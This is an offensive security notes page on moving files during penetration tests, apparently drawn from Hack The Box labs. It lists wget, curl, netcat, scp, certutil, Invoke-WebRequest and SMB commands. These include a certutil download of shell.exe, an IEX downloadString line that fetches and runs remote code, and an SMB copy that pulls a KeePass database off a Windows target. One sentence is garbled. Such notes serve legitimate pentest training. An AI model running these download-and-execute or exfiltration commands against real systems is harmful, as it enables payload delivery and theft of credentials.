---
description: >-
  Offensive security notes for File Transfer, with practical commands,
  exploitation workflow, validation steps, and pentesting context.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# File Transfer

## Linux File Transfer

### `Wget`

```bash
python3 -m http.server 8000
wget http://10.10.11.1:8000/file.pdf
```

### **`Curl:`**

```bash
python3 -m http.server 1234
curl -O http://10.10.11.25:1234/file.pdf
```

### `Netcat`

```bash
nc -lvp 4444 > file.pdf
cat file.pdf | nc 10.10.11.25 4444
```

### `Scp:`

From the source server:

```bash
scp /path/to/file user@10.10.11.25:/path/to/destination
```

From the destination server:

```bash
scp user@10.10.11.1:/path/to/file /path/to/destination
```

## Windows File Transfer

### `Certutil`

```powershell
python3 -m http.server 80
certutil.exe -f -urlcache -split http://10.10.10.10/shell.exe
```

### `Invoke-WebRequest`

```powershell
python3 -m http.server 80
Invoke-WebRequest -Uri "http://10.10.10.10/file.exe" -OutFile "file.exe"
```

### `IEX (Invoke-Expression)`

```powershell
python3 -m http.server 80
IEX(New-object Net.WebClient).downloadString('http://10.10.10.10/file')
```

### `Upload File`

You must ensure that the files are in the appropriate directory to be accessible by the server. Use the following command to effect the upload

```bash
upload /home/jordan/Desktop/htb/return/content/nc.exe
```

### `Partage de fichiers SMB`

```bash
smbserver.py share $(pwd) -smb2support
```

Then access your SMB share at the following address:

```powershell
copy \\10.10.10.10\share\file
```

## Windows to Linux File Transfer

We create an SMB server from our Linux machine to transfer the file. For this, we use `smbserver.py`:

```bash
smbserver.py share $(pwd) -smb2support
```

**Transfer from Windows**\
After the Windows machine, our copies of the file see our hot machine:

```powershell
copy C:\Users\kohsuke\Documents\CEH.kdbx \\10.10.14.9\share\
```

<figure><img src="../.gitbook/assets/image (895).png" alt=""><figcaption></figcaption></figure>
